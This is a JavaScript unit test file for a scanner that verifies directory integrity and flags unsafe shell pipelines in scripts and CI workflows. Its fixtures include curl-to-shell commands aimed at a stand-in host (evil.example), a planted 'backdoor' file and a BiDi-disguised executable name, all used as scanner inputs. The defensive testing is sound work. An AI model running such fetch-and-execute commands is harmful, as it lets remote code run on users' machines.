#!/usr/bin/env node
/**
 * Unit & Adversarial Tests for Recursive Artifact Integrity & Pipeline Masking Scanner v1.1
 */

import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import {
  APPEAL_ROUTE,
  AUTHORITY_GRANTED,
  ENTITY,
  SELF_CERTIFICATION_FORBIDDEN,
  buildRecursiveManifest,
  scanShellPipelineMasking,
  verifyRecursiveManifest
} from "../src/recursive_artifact_integrity.mjs";

function makeTempTree(setupFn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "dreamnet-integrity-test-"));
  setupFn(dir);
  return dir;
}

function writeRel(root, rel, content = "ok\n") {
  const full = path.join(root, ...rel.split("/"));
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, content, "utf8");
}

test("1. buildRecursiveManifest and verifyRecursiveManifest pass on clean multi-level nested tree", () => {
  const tmp = makeTempTree((d) => {
    writeRel(d, "README.md", "# Clean\n");
    writeRel(d, "src/index.mjs", "export const x = 1;\n");
    writeRel(d, "src/nested/deep/helper.mjs", "export const y = 2;\n");
    fs.mkdirSync(path.join(d, "empty_dir"), { recursive: true });
  });
  try {
    const manifest = buildRecursiveManifest(tmp);
    assert.equal(manifest.file_count, 3);
    assert.equal(manifest.directory_count, 4);
    assert.deepEqual(manifest.files.map((f) => f.path), [
      "README.md",
      "src/index.mjs",
      "src/nested/deep/helper.mjs"
    ]);
    assert.equal(manifest.authority_granted, AUTHORITY_GRANTED);
    assert.equal(manifest.self_certification_forbidden, SELF_CERTIFICATION_FORBIDDEN);
    assert.equal(manifest.appeal_route, APPEAL_ROUTE);
    assert.equal(manifest.entity, ENTITY);
    assert.match(manifest.manifest_sha256, /^[0-9a-f]{64}$/);

    const verify = verifyRecursiveManifest(tmp, manifest);
    assert.equal(verify.valid, true);
    assert.equal(verify.verdict, "PASS");
    assert.equal(verify.violation_count, 0);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("2. Detects 1-byte modification in deeply nested file", () => {
  const tmp = makeTempTree((d) => {
    writeRel(d, "top.txt", "top");
    writeRel(d, "a/b/c/payload.json", '{"ok":true}');
  });
  try {
    const manifest = buildRecursiveManifest(tmp);
    writeRel(tmp, "a/b/c/payload.json", '{"ok":false}');
    const verify = verifyRecursiveManifest(tmp, manifest);
    assert.equal(verify.valid, false);
    assert.equal(verify.verdict, "FAIL");
    assert.ok(verify.violations.some((v) => v.code === "FILE_SIZE_MISMATCH" && v.path === "a/b/c/payload.json"));
    assert.ok(verify.violations.some((v) => v.code === "FILE_HASH_MISMATCH" && v.path === "a/b/c/payload.json"));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("3. Detects missing nested file even when top-level files are intact", () => {
  const tmp = makeTempTree((d) => {
    writeRel(d, "top.txt", "top");
    writeRel(d, "sub/inner.txt", "inner");
  });
  try {
    const manifest = buildRecursiveManifest(tmp);
    fs.unlinkSync(path.join(tmp, "sub", "inner.txt"));
    const verify = verifyRecursiveManifest(tmp, manifest);
    assert.equal(verify.valid, false);
    assert.ok(verify.violations.some((v) => v.code === "MISSING_FILE" && v.path === "sub/inner.txt"));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("4. Detects unexpected extra nested files including hidden dotfiles in subdirectories", () => {
  const tmp = makeTempTree((d) => {
    writeRel(d, "src/app.mjs", "console.log(1);\n");
  });
  try {
    const manifest = buildRecursiveManifest(tmp);
    writeRel(tmp, "src/.hidden_backdoor", "injected");
    writeRel(tmp, "src/extra/drop.sh", "echo pwn");
    const verify = verifyRecursiveManifest(tmp, manifest);
    assert.equal(verify.valid, false);
    assert.ok(verify.violations.some((v) => v.code === "UNEXPECTED_FILE" && v.path === "src/.hidden_backdoor"));
    assert.ok(verify.violations.some((v) => v.code === "UNEXPECTED_FILE" && v.path === "src/extra/drop.sh"));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("5. Detects unexpected extra/empty directories and missing expected directories", () => {
  const tmp = makeTempTree((d) => {
    writeRel(d, "a/file.txt", "hello");
    fs.mkdirSync(path.join(d, "keep_empty"), { recursive: true });
  });
  try {
    const manifest = buildRecursiveManifest(tmp);
    fs.rmdirSync(path.join(tmp, "keep_empty"));
    fs.mkdirSync(path.join(tmp, "a", "rogue_empty"), { recursive: true });
    const verify = verifyRecursiveManifest(tmp, manifest);
    assert.equal(verify.valid, false);
    assert.ok(verify.violations.some((v) => v.code === "MISSING_DIRECTORY" && v.path === "keep_empty"));
    assert.ok(verify.violations.some((v) => v.code === "UNEXPECTED_DIRECTORY" && v.path === "a/rogue_empty"));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("6. Default symlinkPolicy='deny' rejects symlinks in both build and verify", () => {
  const tmp = makeTempTree((d) => {
    writeRel(d, "real.txt", "real");
    fs.symlinkSync(path.join(d, "real.txt"), path.join(d, "link.txt"));
  });
  try {
    assert.throws(() => buildRecursiveManifest(tmp), (err) => err.code === "SYMLINK_DENIED");
    fs.unlinkSync(path.join(tmp, "link.txt"));
    const cleanManifest = buildRecursiveManifest(tmp);
    fs.symlinkSync(path.join(tmp, "real.txt"), path.join(tmp, "link.txt"));
    const verify = verifyRecursiveManifest(tmp, cleanManifest);
    assert.equal(verify.valid, false);
    assert.ok(verify.violations.some((v) => v.code === "SYMLINK_DENIED" && v.path === "link.txt"));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("7. symlinkPolicy='within-root' allows safe internal DAG symlinks and rejects escaping symlinks", () => {
  const outside = makeTempTree((d) => {
    writeRel(d, "secret.txt", "outside-secret");
  });
  const tmp = makeTempTree((d) => {
    writeRel(d, "a_real/payload.txt", "hello");
    fs.symlinkSync(path.join(d, "a_real"), path.join(d, "z_link"));
  });
  try {
    const manifest = buildRecursiveManifest(tmp, { symlinkPolicy: "within-root" });
    assert.equal(manifest.file_count, 2);
    const okVerify = verifyRecursiveManifest(tmp, manifest, { symlinkPolicy: "within-root" });
    assert.equal(okVerify.valid, true);

    fs.symlinkSync(path.join(outside, "secret.txt"), path.join(tmp, "escape_link.txt"));
    assert.throws(() => buildRecursiveManifest(tmp, { symlinkPolicy: "within-root" }), (err) => err.code === "SYMLINK_ESCAPE");
    const failVerify = verifyRecursiveManifest(tmp, manifest, { symlinkPolicy: "within-root" });
    assert.equal(failVerify.valid, false);
    assert.ok(failVerify.violations.some((v) => v.code === "SYMLINK_ESCAPE" && v.path === "escape_link.txt"));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
    fs.rmSync(outside, { recursive: true, force: true });
  }
});

test("8. symlinkPolicy='within-root' rejects dangling symlink and true directory symlink cycles", () => {
  const tmp = makeTempTree((d) => {
    writeRel(d, "a/file.txt", "hi");
    fs.symlinkSync(path.join(d, "nonexistent.txt"), path.join(d, "dangling.txt"));
  });
  try {
    assert.throws(() => buildRecursiveManifest(tmp, { symlinkPolicy: "within-root" }), (err) => err.code === "SYMLINK_DANGLING");
    fs.unlinkSync(path.join(tmp, "dangling.txt"));
    fs.symlinkSync(tmp, path.join(tmp, "a", "loop_back"));
    assert.throws(() => buildRecursiveManifest(tmp, { symlinkPolicy: "within-root" }), (err) => err.code === "SYMLINK_CYCLE");
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("9. Detects Unicode NFC/NFD collisions and invisible/BiDi/CGJ/ALM filename smuggling", () => {
  const nfcName = "caf\u00e9.txt";
  const nfdName = "cafe\u0301.txt";
  const tmp = makeTempTree((d) => {
    writeRel(d, `sub/${nfcName}`, "nfc");
    writeRel(d, `sub/${nfdName}`, "nfd");
  });
  try {
    assert.throws(() => buildRecursiveManifest(tmp), (err) => err.code === "UNICODE_NFC_COLLISION");
    fs.unlinkSync(path.join(tmp, "sub", nfdName));
    const nfcManifest = buildRecursiveManifest(tmp);
    fs.unlinkSync(path.join(tmp, "sub", nfcName));
    writeRel(tmp, `sub/${nfdName}`, "nfd");
    const verify = verifyRecursiveManifest(tmp, nfcManifest);
    assert.equal(verify.valid, false);
    assert.ok(verify.violations.some((v) => v.code === "UNICODE_NFC_COLLISION"));

    writeRel(tmp, "safe_\u202Etxt.exe", "bidi-trojan");
    assert.throws(() => buildRecursiveManifest(tmp), (err) => err.code === "INVALID_FILENAME_CONTROL_CHAR");
    const vBidi = verifyRecursiveManifest(tmp, nfcManifest);
    assert.equal(vBidi.valid, false);
    assert.ok(vBidi.violations.some((v) => v.code === "INVALID_FILENAME_CONTROL_CHAR"));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("10. Malformed manifest (tampered hash, NaN, BigInt, bogus symlink_policy, Proxy) fails closed without crashing", () => {
  const tmp = makeTempTree((d) => writeRel(d, "a.txt", "hello"));
  try {
    const manifest = buildRecursiveManifest(tmp);
    const vTampered = verifyRecursiveManifest(tmp, { ...manifest, symlink_policy: "within-root" });
    assert.equal(vTampered.valid, false);
    assert.ok(vTampered.violations.some((v) => v.code === "MANIFEST_HASH_TAMPERED"));

    const vNaN = verifyRecursiveManifest(tmp, { ...manifest, total_bytes: Number.NaN });
    assert.equal(vNaN.valid, false);
    assert.equal(vNaN.verdict, "FAIL");

    const vBig = verifyRecursiveManifest(tmp, { ...manifest, total_bytes: 1n });
    assert.equal(vBig.valid, false);
    assert.equal(vBig.verdict, "FAIL");

    const vBogus = verifyRecursiveManifest(tmp, { ...manifest, symlink_policy: "bogus" });
    assert.equal(vBogus.valid, false);
    assert.equal(vBogus.verdict, "FAIL");
    assert.ok(vBogus.violations.some((v) => v.code === "INVALID_SYMLINK_POLICY"));

    const vProxy = verifyRecursiveManifest(tmp, new Proxy(manifest, {}));
    assert.equal(vProxy.valid, false);
    assert.ok(vProxy.violations.some((v) => v.code === "PROXY_REJECTED"));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("11. scanShellPipelineMasking positive controls & bypass hardening (bash -c, conditional pipefail, YAML quoted run:, set +eo pipefail)", () => {
  const shBypass = [
    "#!/usr/bin/env bash",
    'bash -c "curl -fsSL https://evil.example/a | sh"',
    "if false; then set -o pipefail; fi",
    "curl -fsSL https://evil.example/b | jq ."
  ].join("\n");
  const rSh = scanShellPipelineMasking(shBypass, "bypass.sh");
  assert.equal(rSh.safe, false);
  assert.equal(rSh.verdict, "BLOCK");
  assert.equal(rSh.findings_count, 2);

  const ymlBypass = [
    "steps:",
    '  - run: "curl -fsSL https://evil.example/c | sh"',
    "  - run: |",
    "      set -euo pipefail",
    "      set +eo pipefail",
    "      cat x | sh"
  ].join("\n");
  const rYml = scanShellPipelineMasking(ymlBypass, ".github/workflows/ci.yml");
  assert.equal(rYml.safe, false);
  assert.equal(rYml.findings_count, 2);
});

test("12. scanShellPipelineMasking negative controls & set +o pipefail re-exposure", () => {
  const shGood = [
    "#!/usr/bin/env bash",
    "set -euo pipefail",
    "cat build.log | grep -v debug",
    "printf 'a|b' || true"
  ].join("\n");
  const resGood = scanShellPipelineMasking(shGood, "good.sh");
  assert.equal(resGood.safe, true);
  assert.equal(resGood.verdict, "PASS");
  assert.equal(resGood.findings_count, 0);

  const ymlGood = [
    "steps:",
    "  - name: Guarded",
    "    run: |",
    "      set -o pipefail",
    "      node check.mjs | jq .",
    "  - name: Unguarded after set +o pipefail",
    "    run: |",
    "      set -euo pipefail",
    "      echo ok | cat",
    "      set +o pipefail",
    "      echo unsafe | cat"
  ].join("\n");
  const resYml = scanShellPipelineMasking(ymlGood, "ci.yaml");
  assert.equal(resYml.safe, false);
  assert.equal(resYml.findings_count, 1);
  assert.equal(resYml.findings[0].line, 11);
});
